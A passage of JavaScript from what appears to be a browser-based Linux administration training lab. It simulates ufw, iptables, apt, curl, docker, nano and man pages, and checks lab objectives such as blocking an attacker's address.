    const num=a[1]==='numbered'; f.rules.forEach((r,i)=>L.push(`${num?`[${String(i+1).padStart(2)}] `:''}${pad(r.to,num?22:27)}${pad(r.action,12)}${r.from}`));
    printBlock(L.join('\n'),'ok');
    if(f.rules.some(r=>r.from===ATTACKER&&r.action!=='ALLOW')) world.events.verified_block=true;
    return check();
  }
  if(!elevated){ printLine('ERROR: You need to be root to run this script   (try: sudo ufw ...)','err'); return; }
  if(sub==='enable'){ f.enabled=true; printLine('Firewall is active and enabled on system startup','ok'); renderRack(); return check(); }
  if(sub==='disable'){ f.enabled=false; printLine('Firewall stopped and disabled on system startup','warn'); renderRack(); return check(); }
  if(sub==='reset'){ D().firewall={enabled:false,rules:[]}; printLine('Resetting all rules to installed defaults.','sys'); renderRack(); return check(); }
  if(sub==='default'){ printLine(`Default ${a[2]||'incoming'} policy changed to '${a[1]||'deny'}'`,'ok'); return; }
  if(sub==='delete'){
    const which=a.slice(1).join(' ');
    const before=f.rules.length;
    if(/^\d+$/.test(which)) f.rules=f.rules.filter((_,i)=>i!==+which-1);
    f.rules=f.rules.filter(r=> !( (`${r.action.toLowerCase()} ${r.to}`===which) || (`${r.action.toLowerCase()} from ${r.from}`===which) || (r.to===which.replace(/^allow |^deny /,'')) || (r.port&&`${r.action.toLowerCase()} ${r.port}`===which) ));
    printLine(before!==f.rules.length?'Rule deleted':'Could not delete non-existent rule', before!==f.rules.length?'ok':'err'); renderRack(); return check();
  }
  if(sub==='insert'&&/^\d+$/.test(a[1]||'')&&['allow','deny','reject'].includes(a[2])){
    const n=f.rules.length; cmdUfw(a.slice(2),elevated);
    if(f.rules.length>n){ f.rules.splice(Math.max(0,+a[1]-1),0,f.rules.pop()); check(); } return;
  }
  if(sub==='allow'||sub==='deny'||sub==='reject'){
    const action=sub==='allow'?'ALLOW':sub==='deny'?'DENY':'REJECT';
    const fp=/^from (\S+) to any port (\d+)(?: proto (tcp|udp))?$/.exec(a.slice(1).join(' '));
    if(fp&&isIP(fp[1].split('/')[0])){
      f.rules.push({to:fp[2]+(fp[3]?'/'+fp[3]:''),action,from:fp[1],port:+fp[2],proto:fp[3]||'any'}); printLine('Rule added','ok'); renderRack(); return check();
    }
    if(a[1]==='from'&&isIP(a[2])){
      const ip=a[2];
      f.rules=f.rules.filter(r=>r.from!==ip);
      f.rules.push({to:'Anywhere',action,from:ip});
      printLine('Rule added','ok');
      if(action!=='ALLOW'&&f.rules.some(r=>r.port&&r.action==='ALLOW')&&!/\binsert\b/.test(world.lastLine))
        printLine(`(ufw matches top-down: on a real host, put this above your ALLOW rules with  sudo ufw insert 1 ${sub} from ${ip})`,'sys'); renderRack(); return check();
    }
    let spec=a[1];
    const appMap={ssh:'22/tcp',http:'80/tcp',https:'443/tcp','openssh':'22/tcp','nginx':'80/tcp'};
    if(appMap[(spec||'').toLowerCase()]) spec=appMap[spec.toLowerCase()];
    const m=/^(\d+)(?:\/(tcp|udp))?$/.exec(spec||'');
    if(!m){ printLine(`ERROR: Could not find a profile matching '${a.slice(1).join(' ')}'`,'err'); return; }
    const port=+m[1], proto=m[2]||'tcp', to=m[2]?`${port}/${proto}`:`${port}`;
    const old=f.rules.length; f.rules=f.rules.filter(r=>r.port!==port||r.from!=='Anywhere');
    printLine(old!==f.rules.length?'Rule updated':'Rule added','ok');
    f.rules.push({to,action,from:'Anywhere',port,proto}); renderRack(); return check();
  }
  printLine('ERROR: Invalid syntax   (usage: ufw allow|deny <port>[/proto] | ufw deny from <ip> | ufw enable | ufw status)','err');
}
function iptParseRule(toks){
  const r={ raw:toks.join(' '), in:null, out:null, proto:null, dport:null, sport:null, src:null, dst:null, ctstate:null, target:null };
  for(let i=0;i<toks.length;i++){
    const t=toks[i];
    if(t==='-i') r.in=toks[++i];
    else if(t==='-o') r.out=toks[++i];
    else if(t==='-p') r.proto=(toks[++i]||'').toLowerCase();
    else if(t==='--dport') r.dport=toks[++i];
    else if(t==='--sport') r.sport=toks[++i];
    else if(t==='-s') r.src=(toks[++i]||'').replace(/\/32$/,'');
    else if(t==='-d') r.dst=toks[++i];
    else if(t==='--ctstate'||t==='--state') r.ctstate=toks[++i];
    else if(t==='-m'){ i++; } // module name (conntrack/state/tcp) — skip, options parsed above
    else if(t==='-j') r.target=toks[++i];
  }
  return r;
}
function iptChain(name){ const t=(name||'').toUpperCase(); return ['INPUT','OUTPUT','FORWARD'].includes(t)?t:null; }
/* drop ufw mirrors whose iptables rule is gone */
function iptUnmirror(){ const d=D(); world.events.ipt_listed=false; d.firewall.rules=d.firewall.rules.filter(r=>!r.mirror||d.iptables.INPUT.some(x=>x.src===r.from&&x.target==='DROP')); }
function cmdIptables(a, elevated){
  if(!elevated){ printLine("iptables v1.8.10 (nf_tables): can't initialize iptables table `filter': Permission denied (you must be root)",'err'); return; }
  const ipt=D().iptables;
  // -P chain target
  if(a[0]==='-P'||a[0]==='--policy'){
    const ch=iptChain(a[1]), tgt=(a[2]||'').toUpperCase();
    if(!ch||!['ACCEPT','DROP','REJECT'].includes(tgt)){ printLine('Bad policy name. Usage: iptables -P <chain> ACCEPT|DROP','err'); return; }
    if(ch==='INPUT'&&tgt==='DROP'&&!ipt.INPUT.some(r=>r.proto==='tcp'&&r.dport==='22'&&r.target==='ACCEPT'))
      printLine('warning: INPUT policy is now DROP but nothing yet permits SSH (tcp/22) — on a remote box this would lock you out.','warn');
    ipt.policy[ch]=tgt; world.events.ipt_listed=false; renderRack(); return check();
  }
  // -A / -I chain rule...
  if(a[0]==='-A'||a[0]==='--append'||a[0]==='-I'||a[0]==='--insert'){
    const ch=iptChain(a[1]); if(!ch){ printLine(`iptables: No chain/target/match by that name.`,'err'); return; }
    let rest=a.slice(2);
    if((a[0]==='-I'||a[0]==='--insert')&&/^\d+$/.test(rest[0])) rest=rest.slice(1); // insert position
    const rule=iptParseRule(rest);
    if(!rule.target){ printLine("iptables: a target is required (add  -j ACCEPT  or  -j DROP)",'err'); return; }
    if(a[0]==='-A'||a[0]==='--append') ipt[ch].push(rule); else ipt[ch].unshift(rule);
    // keep ufw-model mirror in sync so the incident lab accepts iptables blocks too
    if(ch==='INPUT'&&rule.src&&rule.target==='DROP'&&!D().firewall.rules.some(r=>r.from===rule.src&&r.action==='DENY'))
      D().firewall.rules.push({to:'Anywhere',action:'DENY',from:rule.src,mirror:true});
    world.events.ipt_listed=false; renderRack(); return check();
  }
  // -D chain : delete by matching raw
  if(a[0]==='-D'||a[0]==='--delete'){
    const ch=iptChain(a[1]); if(!ch){ printLine('iptables: Bad chain.','err'); return; }
    const want=a.slice(2).join(' ');
    const before=ipt[ch].length; ipt[ch]=/^\d+$/.test(want)?ipt[ch].filter((_,i)=>i!==+want-1):ipt[ch].filter(r=>r.raw!==want); iptUnmirror();
    printLine(before!==ipt[ch].length?'':'iptables: Bad rule (does a matching rule exist in that chain?).', before!==ipt[ch].length?'out':'err'); renderRack(); return check();
  }
  // -F [chain]
  if(a[0]==='-F'||a[0]==='--flush'){ const ch=iptChain(a[1]); if(ch) ipt[ch]=[]; else { ipt.INPUT=[];ipt.OUTPUT=[];ipt.FORWARD=[]; } iptUnmirror(); renderRack(); return check(); }
  // -S  list rules in command form
  if(a[0]==='-S'||a[0]==='--list-rules'){
    const L=[]; for(const ch of ['INPUT','FORWARD','OUTPUT']){ L.push(`-P ${ch} ${ipt.policy[ch]}`); }
    for(const ch of ['INPUT','FORWARD','OUTPUT']) ipt[ch].forEach(r=>L.push(`-A ${ch} ${r.raw}`));
    printBlock(L.join('\n')); world.events.ipt_listed=true; return check();
  }
  // -L [chain] [-n] [-v]
  if(a[0]==='-L'||a[0]==='--list'||a.includes('-L')){
    const verbose=a.includes('-v');
    const only=a.filter(x=>!x.startsWith('-'))[0];
    const chains=only?[iptChain(only)].filter(Boolean):['INPUT','FORWARD','OUTPUT'];
    const L=[];
    chains.forEach(ch=>{
      L.push(`Chain ${ch} (policy ${ipt.policy[ch]})`);
      L.push(verbose?' pkts bytes target     prot opt in     out     source               destination'
                    :'target     prot opt source               destination');
      ipt[ch].forEach(r=>{
        const extras=[];
        if(r.ctstate) extras.push('ctstate '+r.ctstate.toUpperCase().split(',').reverse().join(','));
        if(r.proto&&r.dport) extras.push(`${r.proto} dpt:${r.dport}`);
        const src=r.src?(r.src.includes('/')?r.src:r.src+'/32'):'0.0.0.0/0';
        if(verbose) L.push(`    0     0 ${pad(r.target||'',10)} ${pad(r.proto||'all',4)} --  ${pad(r.in||'*',6)} ${pad(r.out||'*',6)} ${pad(src,20)} ${pad('0.0.0.0/0',20)} ${extras.join(' ')}`.replace(/\s+$/,''));
        else L.push(`${pad(r.target||'',10)} ${pad(r.proto||'all',4)} --  ${pad(src,20)} ${pad('0.0.0.0/0',19)} ${extras.join(' ')}`.replace(/\s+$/,''));
      });
      L.push('');
    });
    printBlock(L.join('\n').replace(/\n+$/,'')); world.events.ipt_listed=true; return check();
  }
  printLine("iptables: unsupported option. This lab supports -A/-I, -D, -P, -F, -L [-n|-v], -S.",'sys');
}

/* ---- packages ---- */
function cmdApt(a, elevated){
  const action=a[0], pkg=a.filter(x=>!x.startsWith('-'))[1];
  const e=D().interfaces.eth0;
  const online = e.up&&e.ip&&D().routes.find(r=>r.default);
  if(action==='update'){
    if(!elevated){ printLine('Reading package lists... Done'); printLine('E: Could not open lock file /var/lib/apt/lists/lock - open (13: Permission denied)','err'); printLine('E: Unable to lock directory /var/lib/apt/lists/   (try sudo)','err'); return; }
    if(!online){ printLine("Err:1 http://archive.ubuntu.com/ubuntu noble InRelease\n  Temporary failure resolving 'archive.ubuntu.com'",'err'); return; }
    printBlock('Hit:1 http://archive.ubuntu.com/ubuntu noble InRelease\nHit:2 http://security.ubuntu.com/ubuntu noble-security InRelease\nReading package lists... Done');
    return;
  }
  if(action!=='install'){ printLine(`E: Invalid operation ${action||''}`,'err'); return; }
  if(!pkg){ printLine('E: You must specify at least one package to install','err'); return; }
  if(!elevated){ printLine('E: Could not open lock file /var/lib/dpkg/lock-frontend - open (13: Permission denied)','err'); printLine(`E: Unable to acquire the dpkg frontend lock (/var/lib/dpkg/lock-frontend), are you root?   (try: sudo apt install ${pkg})`,'err'); return; }
  if(!online){ printLine('Reading package lists... Done'); printLine(`Err:1 http://archive.ubuntu.com/ubuntu noble/main amd64 ${pkg}`,'err'); printLine("  Temporary failure resolving 'archive.ubuntu.com'   (is the network up?)",'err'); return; }
  if(APT[pkg]) return aptInstall(pkg);
  if(pkg==='nginx'){
    if(D().services.nginx.installed){ printBlock('Reading package lists... Done\nBuilding dependency tree... Done\nnginx is already the newest version (1.24.0-2ubuntu7).\n0 upgraded, 0 newly installed, 0 to remove and 0 not upgraded.'); return; }
    printBlock(
`Reading package lists... Done
Building dependency tree... Done
Reading state information... Done
The following NEW packages will be installed:
  nginx nginx-common
0 upgraded, 2 newly installed, 0 to remove and 0 not upgraded.
Need to get 612 kB of archives.
Get:1 http://archive.ubuntu.com/ubuntu noble/main amd64 nginx-common all 1.24.0-2ubuntu7 [31.2 kB]
Get:2 http://archive.ubuntu.com/ubuntu noble/main amd64 nginx amd64 1.24.0-2ubuntu7 [580 kB]
Fetched 612 kB in 1s (612 kB/s)
Selecting previously unselected package nginx-common.
Unpacking nginx-common (1.24.0-2ubuntu7) ...
Unpacking nginx (1.24.0-2ubuntu7) ...
Setting up nginx-common (1.24.0-2ubuntu7) ...
Setting up nginx (1.24.0-2ubuntu7) ...`);
    printLine('invoke-rc.d: policy-rc.d denied execution of start.   (service installed but not started)','sys');
    printLine('Processing triggers for man-db (2.12.0-4) ...','sys');
    D().services.nginx.installed=true; seedNginx(D());
    if(!D().packages.includes('nginx')) D().packages.push('nginx');
    renderRack(); return check();
  }
  printBlock(`Reading package lists... Done\nBuilding dependency tree... Done\nE: Unable to locate package ${pkg}   (this lab mirror has: nginx, ${Object.keys(APT).join(', ')})`,'err');
}

/* ---- http client ---- */
function cmdCurl(a, cmd){
  const takesValue=cmd==='curl'?/^(--cacert|--max-time|--connect-timeout|-[moHXwudA])$/:/^-[OT]$/, url=a.find((x,i)=>!x.startsWith('-')&&!takesValue.test(a[i-1]||''))||'';
  if(!url){ printLine(`${cmd}: try '${cmd} --help' for more information`,'sys'); return; }
  if(httpExtra(url,a,cmd)) return;
  const m=/^(?:https?:\/\/)?([a-z0-9.\-]+)(?::(\d+))?(\/\S*)?$/i.exec(url);
  const host=m?m[1]:'';
  const port=m&&m[2]?+m[2]:80;
  const isLocal=['localhost','127.0.0.1',D().interfaces.eth0.ip].includes(host);
  const refuse=()=> printLine(cmd==='curl'?`curl: (7) Failed to connect to ${host} port ${port} after 0 ms: Connection refused`:`${host}:${port} failed: Connection refused.`,'err');
  if(isLocal){
    // port 80 → nginx on the host
    if(port===80){
      if(!D().services.nginx.running){ refuse(); return; }
      const node=fsGet('/var/www/html/index.html');
      if(cmd==='wget'){ printLine('HTTP request sent, awaiting response... 200 OK','ok'); printLine(`Saving to: 'index.html'   [${(node.c||'').length}]`); }
      else if(a.includes('-I')) printBlock('HTTP/1.1 200 OK\nServer: nginx/1.24.0 (Ubuntu)\nContent-Type: text/html');
      else printBlock(node.c);
      world.events.curl_ok=true; return check();
    }
    // other port → a running container that publishes it
    const c=(D().docker.containers||[]).find(c=>c.running && new RegExp(`(^|,)0\\.0\\.0\\.0:${port}->`).test(c.ports));
    if(!c){ refuse(); return; }
    const body = c.body?c.body:/company-web/.test(c.image) ? '{"status":"ok","service":"company-web","version":"1.0"}' : 'hello from '+c.image;
    if(a.includes('-I')) printBlock(`HTTP/1.1 200 OK\nServer: gunicorn\nContent-Type: application/json`);
    else printLine(body);
    world.events.docker_curl_ok=true; return check();
  }
  const e=D().interfaces.eth0;
  if(e.up&&e.ip&&D().routes.find(r=>r.default)) printLine(`${cmd}: (28) Connection timed out   (external sites are not simulated in this lab)`,'warn');
  else printLine(`${cmd}: (6) Could not resolve host ${host}   (network is down)`,'err');
}

/* ---- docker / CI ---- */
function hex(n){ let s=''; while(s.length<n) s+=Math.floor(Math.random()*16).toString(16); return s; }
function dockerImageByRef(ref){
  const [repo,tag]=ref.includes(':')?ref.split(':'):[ref,'latest'];
  return D().docker.images.find(i=>i.repo===repo&&i.tag===tag);
}
function cmdDocker(a){
  const dk=D().docker; const sub=a[0];
  if(!sub||sub==='--help'){ printBlock('Usage: docker COMMAND\n  build  run  ps  images  logs  tag  push  pull  stop  start  rm  exec  version','sys'); return; }
  if(sub==='--version'||sub==='version'){ printLine('Docker version 27.1.1, build 6312585'); return; }
  if(sub==='info'){ printBlock(`Client: Docker Engine\n Containers: ${dk.containers.length}\n Images: ${dk.images.length}\n Server Version: 27.1.1`); return; }

  if(sub==='compose') return cmdCompose(a.slice(1));
  if(sub==='build'){
    const ti=a.indexOf('-t'); const ref=ti>=0?a[ti+1]:null;
    const ctx=a[a.length-1]&&!a[a.length-1].startsWith('-')&&a[a.length-1]!==ref?a[a.length-1]:'.';
    const ctxPath=resolvePath(ctx);
    const dfile=fsGet(ctxPath+'/Dockerfile');
    if(!dfile||dfile.t!=='f'){ printLine(`unable to prepare context: path ${ctx} not found or has no Dockerfile`,'err'); printLine('(cd into ~/app first, where the Dockerfile lives)','sys'); return; }
    if(!ref){ printLine('"docker build" requires -t name[:tag]','err'); return; }
    const [repo,tag]=ref.includes(':')?ref.split(':'):[ref,'latest'];
    const steps=dfile.c.split('\n').filter(l=>l.trim()&&!l.trim().startsWith('#'));
    printLine(`[+] Building 2.4s (${steps.length+2}/${steps.length+2}) FINISHED`,'sys');
    steps.forEach((s,i)=>printLine(` => [${i+1}/${steps.length}] ${s.trim().slice(0,60)}`,'out'));
    const id=hex(12);
    printLine(` => exporting to image`,'out');
    printLine(` => => writing image sha256:${hex(12)}...`,'out');
    printLine(`Successfully built ${id}`,'ok');
    printLine(`Successfully tagged ${repo}:${tag}`,'ok');
    dk.images=dk.images.filter(i=>!(i.repo===repo&&i.tag===tag));
    dk.images.push({repo,tag,id,created:'1 second ago',size:'142MB'});
    world.events.docker_built=true; renderRack(); return check();
  }
  if(sub==='images'){
    const L=['REPOSITORY              TAG       IMAGE ID       CREATED          SIZE'];
    dk.images.forEach(i=>L.push(`${pad(i.repo,24)}${pad(i.tag,10)}${pad(i.id,15)}${pad(i.created,17)}${i.size}`));
    if(dk.images.length===0) printBlock(L[0]); else printBlock(L.join('\n')); return;
  }
  if(sub==='pull'){
    const ref=a[1]; if(!ref){ printLine('"docker pull" requires exactly 1 argument.','err'); return; }
    const [repo,tag]=ref.includes(':')?ref.split(':'):[ref,'latest'];
    printLine(`${tag}: Pulling from ${repo}`,'sys'); printLine(`${hex(12)}: Pull complete`,'out');
    printLine(`Digest: sha256:${hex(12)}...`,'out'); printLine(`Status: Downloaded newer image for ${repo}:${tag}`,'ok');
    dk.images.push({repo,tag,id:hex(12),created:'2 seconds ago',size:'77MB'}); return;
  }
  if(sub==='run'){
    const opts=a.slice(1); let name=null, det=false, ports=[]; let imageRef=null;
    for(let i=0;i<opts.length;i++){ const t=opts[i];
      if(t==='-d'||t==='--detach') det=true;
      else if(t==='-p'||t==='--publish') ports.push(opts[++i]);
      else if(t==='--name') name=opts[++i];
      else if(t==='-e'||t==='--env'||t==='-v'||t==='--volume'||t==='--network') i++;
      else if(t.startsWith('-')) { /* ignore unknown flag */ }
      else if(!imageRef){ imageRef=t; break; }
    }
    if(!imageRef){ printLine('"docker run" requires at least 1 argument (an image).','err'); return; }
    if(!dockerImageByRef(imageRef)){ printLine(`Unable to find image '${imageRef.includes(':')?imageRef:imageRef+':latest'}' locally`,'err'); printLine('docker: Error response from daemon: pull access denied or repository does not exist.','err'); printLine('(build it first:  docker build -t '+imageRef+' .)','sys'); return; }
    name = name || (['brave','clever','nifty','eager'][Math.floor(Math.random()*4)]+'_'+['tesla','curie','bohr','hopper'][Math.floor(Math.random()*4)]);
    if(dk.containers.some(c=>c.name===name)){ printLine(`docker: Error response from daemon: Conflict. The container name "/${name}" is already in use.`,'err'); return; }
    const portStr=ports.map(p=>{ const [h,c]=p.split(':'); return `0.0.0.0:${h}->${c}/tcp`; }).join(', ');
    const id=hex(12);
    dk.containers.push({id,name,image:imageRef,ports:portStr,running:true,status:'Up 1 second',created:'1 second ago'});
    if(det) printLine(hex(64));
    else { printLine(`[gunicorn] Listening at: http://0.0.0.0:80 (1)`,'out'); printLine('(running in foreground; container also registered — use docker ps)','sys'); }
    world.events.docker_ran=true; renderRack(); return check();
  }
  if(sub==='ps'){
    const all=a.includes('-a')||a.includes('--all');
    const list=dk.containers.filter(c=>all||c.running);
    const L=['CONTAINER ID   IMAGE                CREATED          STATUS          PORTS                    NAMES'];
    list.forEach(c=>L.push(`${pad(c.id,15)}${pad(c.image,21)}${pad(c.created,17)}${pad(c.running?c.status:/^Exited/.test(c.status)?c.status:'Exited (0)',16)}${pad(c.ports||'',25)}${c.name}`));
    printBlock(list.length?L.join('\n'):L[0]); world.events.docker_ps=true; return;
  }
  if(sub==='logs'){
    const c=dk.containers.find(c=>c.name===a[a.length-1]||c.id.startsWith(a[a.length-1]||'~'));
    if(!c){ printLine(`Error: No such container: ${a[a.length-1]||''}`,'err'); return; }
    if(c.log) return printBlock(c.log.join('\n'));
    printBlock(
`[2026-10-04 06:10:02 +0000] [1] [INFO] Starting gunicorn 22.0.0
[2026-10-04 06:10:02 +0000] [1] [INFO] Listening at: http://0.0.0.0:80 (1)
[2026-10-04 06:10:02 +0000] [1] [INFO] Using worker: sync
[2026-10-04 06:10:02 +0000] [7] [INFO] Booting worker with pid: 7`);
    world.events.docker_logs=true; return;
  }
  if(sub==='tag'){
    const src=a[1], dst=a[2];
    const img=dockerImageByRef(src||'');
    if(!img){ printLine(`Error response from daemon: No such image: ${src}`,'err'); return; }
    if(!dst){ printLine('"docker tag" requires exactly 2 arguments.','err'); return; }
    const [repo,tag]=dst.includes(':')?dst.split(':'):[dst,'latest'];
    dk.images.push({repo,tag,id:img.id,created:img.created,size:img.size}); return;
  }
  if(sub==='push'){
    const ref=a[1]; if(!ref){ printLine('"docker push" requires exactly 1 argument.','err'); return; }
    const img=dockerImageByRef(ref);
    if(!img){ printLine(`An image does not exist locally with the tag: ${ref}`,'err'); printLine('(tag it first:  docker tag company-web:1.0 '+ref+')','sys'); return; }
    const [repo,tag]=ref.includes(':')?ref.split(':'):[ref,'latest'];
    printLine(`The push refers to repository [${repo}]`,'sys');
    printLine(`${hex(12)}: Pushed`,'out'); printLine(`${hex(12)}: Pushed`,'out');
    printLine(`${tag}: digest: sha256:${hex(12)}... size: 1996`,'ok');
    if(!dk.pushed.includes(`${repo}:${tag}`)) dk.pushed.push(`${repo}:${tag}`);
    world.events.docker_pushed=true; return check();
  }
  if(sub==='stop'||sub==='start'||sub==='rm'||sub==='restart'){
    const target=a[a.length-1]; const c=dk.containers.find(c=>c.name===target||c.id.startsWith(target||'~'));
    if(!c){ printLine(`Error response from daemon: No such container: ${target||''}`,'err'); return; }
    if(sub==='stop'){ c.running=false; c.status='Exited (0)'; } 
    if(sub==='start'||sub==='restart'){ c.running=true; c.status='Up 1 second'; }
    if(sub==='rm'){ if(c.running){ printLine(`Error response from daemon: cannot remove running container ${c.name} (stop it first)`,'err'); return; } dk.containers=dk.containers.filter(x=>x!==c); }
    printLine(c.name); renderRack(); return check();
  }
  if(sub==='rmi'){ const ref=a[1]; dk.images=dk.images.filter(i=>`${i.repo}:${i.tag}`!==ref&&i.repo!==ref); printLine('Untagged: '+ref); return; }
  if(sub==='exec'){
    const c=dk.containers.find(c=>c.name===a[2]||c.id.startsWith(a[2]||'~'));
    if(!c){ printLine(`Error response from daemon: No such container: ${a[2]||''}`,'err'); return; }
    printLine('(exec output is not simulated in this lab)','sys'); return;
  }
  if(didYouMean(sub,['build','run','ps','images','logs','tag','push','pull','stop','start','rm','rmi','exec','version','info','restart'],'docker ')) { world.status=1; return; }
  printLine(`docker: '${sub}' is not supported in this lab.`,'sys');
}
function runScript(path, invoked){
  const node=fsGet(path);
  if(!node||node.t!=='f'){ printLine(`bash: ${invoked}: No such file or directory`,'err'); return true; }
  if(SCRIPTS[path]){ SCRIPTS[path](node); return true; }
  if(/run-ci\.sh$/.test(path)||/\/ci\.sh$/.test(path)){
    printLine('running test suite...','out');
    printBlock('============================= test session starts =============================\nplatform linux -- Python 3.12.3, pytest-8.2.0\ncollected 1 item\n\ntest_app.py .                                                           [100%]\n\n============================== 1 passed in 0.06s ==============================');
    world.events.ci_passed=true; check(); return true;
  }
  printLine(`${invoked}: executed (no scripted output)`,'sys'); return true;
}

/* ---- nano ---- */
function cmdNano(a, elevated){
  const file=a.find(x=>!x.startsWith('-'));
  if(!file){ printLine('nano: a file name is required in this lab, e.g.  nano /etc/ssh/sshd_config','err'); return; }
  const path=resolvePath(file); const node=fsGet(path);
  if(node&&node.t==='d'){ printLine(`nano: ${file}: Is a directory`,'err'); return; }
  if(node&&!canRead(path,node)){ printLine(`[ Error reading ${path}: Permission denied ]   (try: sudo nano ${file})`,'err'); return; }
  openEditor(path, node?node.c:'', elevated);
}
function openEditor(path, content, elevated){
  world.editor={open:true, path, elevated};
  $('#edTitle').textContent=`GNU nano 7.2          ${path}`;
  $('#ed-area').value=content;
  $('#edStatus').textContent = fsGet(path)?'':'[ New File ]';
  world.editor.saved=content; world.editor.asking=false; $('#edAsk').hidden=true;
  $('#editor').classList.add('open');
  setTimeout(()=>$('#ed-area').focus(),30);
}
function closeEditor(){
  const done=world.editor.done; world.editor.open=false; world.editor.asking=false; world.editor.done=null; $('#edAsk').hidden=true; $('#editor').classList.remove('open');
  printLine(`[ nano closed: ${world.editor.path} ]`,'sys');  if(done) done();
  $('#cmd').focus(); persist();
}
/* ^X: leave at once when nothing changed, otherwise ask first like real nano */
function requestCloseEditor(){
  if($('#ed-area').value===world.editor.saved) return closeEditor();
  world.editor.asking=true; $('#edStatus').textContent='Save modified buffer?'; $('#edAsk').hidden=false; $('#edYes').focus();
}
function answerEditor(yes){
  world.editor.asking=false; $('#edAsk').hidden=true;
  if(yes===null){ $('#edStatus').textContent='[ Cancelled ]'; $('#ed-area').focus(); return; }
  if(yes&&!editorWrite()){ $('#ed-area').focus(); return; }
  closeEditor();
}
function editorWrite(){
  const {path, elevated}=world.editor;
  if(needsRoot(path)&&!elevated){
    $('#edStatus').textContent=`[ Error writing ${path}: Permission denied ]   (exit, then reopen with: sudo nano ${path})`;
    return false;
  }
  const val=$('#ed-area').value;
  world.editor.saved=val;
  const n=val.split('\n').length;
  $('#edStatus').textContent=`[ Wrote ${n} line${n!==1?'s':''} ]`;
  putFile(path,val); persist();
  return true;
}
function parseSshd(text){
  const cfg=D().services.ssh.config;
  let root=null, pass=null, port=null;
  text.split('\n').forEach(raw=>{
    const l=raw.trim(); if(!l||l.startsWith('#')) return;
    const m=l.split(/\s+/);
    if(/^PermitRootLogin$/i.test(m[0])) root=(m[1]||'').toLowerCase();
    if(/^PasswordAuthentication$/i.test(m[0])) pass=(m[1]||'').toLowerCase();
    if(/^Port$/i.test(m[0])) port=m[1];
  });
  cfg.PermitRootLogin = root===null ? 'prohibit-password' : root;   // sshd default when absent
  if(pass!==null) cfg.PasswordAuthentication=pass;
  if(port!==null) cfg.Port=port;
  world.events.sshd_restarted=false;   // config changed on disk; a restart is needed to apply it
  renderRack();
}

/* ---- help / man ---- */
function cmdHelp(){
  printBlock(
`Available commands on this host (they behave like real Ubuntu):

  navigate   ls  cd  pwd  cat  head  tail  find  nano
  text       grep  awk  sed  cut  sort  uniq  wc  tr  tee
  shell      a | b    a && b    a || b    a ; b    > file    >> file    << EOF    !!
             X=5  $X  $(cmd)  $?  export  alias    for x in …; do …; done    if [ … ]; then …; fi
  files+     ln -s  touch  basename  dirname  xargs  printf  seq  test  read
  system     whoami  id  ps  df  du  free  journalctl  uptime  useradd|userdel|usermod|passwd -l
  files      chmod  chown  stat  cp  mv  tar  diff
  users      groups  groupadd  usermod -aG  gpasswd -d  visudo -cf  crontab -l|-e
  processes  top  ps aux  pgrep  kill  pkill  uptime
  network    ip a   ip addr add   ip link set   ip route add   ifconfig   ping   ss   nc   traceroute
             dig  nslookup  lsof -i  tcpdump
  services   systemctl start|stop|restart|enable|status <svc>   curl
  firewall   ufw allow|deny|enable|status   iptables -A|-P|-L|-S
  packages   apt update   apt install <pkg>
  security   ssh  ssh-keygen  ssh-copy-id  openssl  nginx -t  fail2ban-client
  monitoring promtool check|query   curl :9100/metrics   curl :9090/api/v1/alerts
  devops     docker  docker compose  git  kubectl  terraform   ./run-ci.sh   make test
  meta       help  hint  objectives  mission  clear  history  man <cmd>

Privileged actions need  sudo  (e.g. sudo systemctl start nginx), exactly
like production. Type  hint  for a nudge toward the next objective.`,'info');
}
function cmdMan(name){
  const M={
    ip:'ip - show / manipulate routing, network devices, interfaces\n  ip addr                         show addresses\n  ip addr add <ip>/<cidr> dev <if>\n  ip link set <if> up|down\n  ip route                        show routes\n  ip route add default via <gw>',
    systemctl:'systemctl - control the systemd system and service manager\n  systemctl {start|stop|restart|enable|disable|status} <unit>',
    ufw:'ufw - program for managing a netfilter firewall\n  ufw allow <port>[/<proto>]   ufw allow ssh|http\n  ufw deny from <ip>           ufw enable | disable | status',
    ping:'ping - send ICMP ECHO_REQUEST to network hosts\n  ping [-c count] <host>',
    nano:'nano - a small, friendly text editor\n  ^O writes the file, ^X exits, ^K cuts a line',
    apt:'apt - command-line interface for the package management system\n  apt update   apt install <pkg>',
    grep:'grep - print lines that match patterns\n  grep [-i] [-c] PATTERN FILE',
    ss:'ss - another utility to investigate sockets\n  ss -tn      (tcp, numeric)',
    curl:'curl - transfer a URL\n  curl [-I] <url>',
    chmod:'chmod - change file mode bits\n  chmod 640 <file>      owner rw, group r, others nothing\n  chmod u+x <file>      add execute for the owner\n  digits: 4 read + 2 write + 1 execute, for owner, group, others',
    chown:'chown - change file owner and group\n  chown [-R] <user>:<group> <path>',
    tar:'tar - an archiving utility\n  tar -czf <archive.tar.gz> <dir>      create, gzip\n  tar -tzf <archive.tar.gz>            list\n  tar -xzf <archive.tar.gz> -C <dir>   extract into <dir>',
    crontab:'crontab(5) - lines in /etc/cron.d have five time fields, a user and a command\n  minute hour day-of-month month day-of-week user command\n  0 2 * * * root /usr/local/bin/backup.sh      every day at 02:00\ncrontab(1) - the personal schedule of one account; the same line without the user field\n  crontab -l   crontab -e   crontab -r   crontab <file>',
    bash:'bash - GNU Bourne-Again SHell\n  NAME=value            set a variable, read it back with $NAME\n  $(command)            put the output of a command into the line\n  $((2 + 3))            arithmetic\n  for f in *.log; do echo $f; done\n  if [ -f /etc/passwd ]; then echo yes; fi\n  while read -r line; do echo $line; done < file',
    test:'test, [ - check file types and compare values\n  [ -f <file> ]   [ -d <dir> ]   [ -z "$X" ]   [ "$A" = "$B" ]   [ 3 -gt 2 ]',
    ln:'ln - make links between files\n  ln -s <target> <link>',
    xargs:'xargs - build and execute command lines from standard input\n  cat list.txt | xargs -n 1 echo\n  ls *.log | xargs -I{} cp {} /tmp/{}',
    dig:'dig - DNS lookup utility\n  dig [+short] [@server] <name> [type]',
    lsof:'lsof - list open files\n  sudo lsof -i :80      who listens on port 80\n  sudo lsof +L1         deleted files that still take up space',
    tcpdump:'tcpdump - dump traffic on a network\n  sudo tcpdump -i eth0 -c 5 port 22',
    promtool:'promtool - tooling for the Prometheus monitoring system\n  promtool check config <file>\n  promtool check rules <file>\n  promtool query instant <server> <expr>',
    ssh:'ssh - OpenSSH remote login client\n  ssh [-o Option=value] user@host\n  ssh-keygen -t ed25519   ssh-copy-id user@host',
    'sudo':'sudo - execute a command as another user (root)\n  sudo <command>'
  };
  if(!name){ printLine('What manual page do you want?\nFor example, try \'man ip\'.','sys'); return; }
